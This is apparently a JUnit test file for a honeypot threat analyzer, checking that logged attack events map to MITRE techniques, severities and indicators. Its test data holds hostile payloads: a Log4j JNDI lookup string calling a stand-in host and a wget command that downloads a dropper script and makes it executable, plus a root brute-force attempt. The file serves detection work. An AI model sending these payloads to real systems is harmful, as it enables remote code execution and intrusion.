package com.sec.honeypot;

import com.sec.honeypot.analyzer.ThreatAnalyzer;
import com.sec.honeypot.model.AdversaryProfile;
import com.sec.honeypot.model.AttackEvent;
import com.sec.honeypot.model.ServiceType;
import com.sec.honeypot.model.Severity;
import org.junit.jupiter.api.Test;

import static org.junit.jupiter.api.Assertions.*;

class ThreatAnalyzerTest {

    private final ThreatAnalyzer analyzer = new ThreatAnalyzer();

    @Test
    void analyzesLog4jJndiAsCriticalT1190() {
        AttackEvent event = new AttackEvent();
        event.setSourceIp("203.0.113.10");
        event.setServiceType(ServiceType.HTTP);
        event.setAdversaryProfile(AdversaryProfile.WEB_EXPLOITER);
        event.setPayload("GET / HTTP/1.1 | User-Agent: ${jndi:ldap://evil.sim/a}");

        analyzer.analyze(event);

        assertEquals("T1190", event.getMitreTechniqueId());
        assertEquals("Log4j JNDI Injection", event.getAttackCategory());
        assertEquals(Severity.CRITICAL, event.getSeverity());
        assertTrue(event.getRiskScore() >= 80);
        assertTrue(event.getIocs().contains("sig:jndi-lookup"));
    }

    @Test
    void analyzesSshDropperAsCriticalT1059() {
        AttackEvent event = new AttackEvent();
        event.setSourceIp("185.220.101.47");
        event.setServiceType(ServiceType.SSH);
        event.setAdversaryProfile(AdversaryProfile.APT_INTRUDER);
        event.setPayload("wget http://198.51.100.22/dropper.sh && chmod +x dropper.sh");

        analyzer.analyze(event);

        assertEquals("T1059", event.getMitreTechniqueId());
        assertEquals("Remote Payload Execution", event.getAttackCategory());
        assertEquals(Severity.CRITICAL, event.getSeverity());
        assertTrue(event.getIocs().contains("sha256:"));
    }

    @Test
    void analyzesBruteForceAsT1110() {
        AttackEvent event = new AttackEvent();
        event.setSourceIp("45.155.205.91");
        event.setServiceType(ServiceType.SSH);
        event.setAdversaryProfile(AdversaryProfile.BOTNET_SCANNER);
        event.setPayload("SSH Login Attempt user:root pass:123456");

        analyzer.analyze(event);

        assertEquals("T1110", event.getMitreTechniqueId());
        assertEquals("Credential Brute Force", event.getAttackCategory());
        assertEquals(Severity.MEDIUM, event.getSeverity());
    }
}
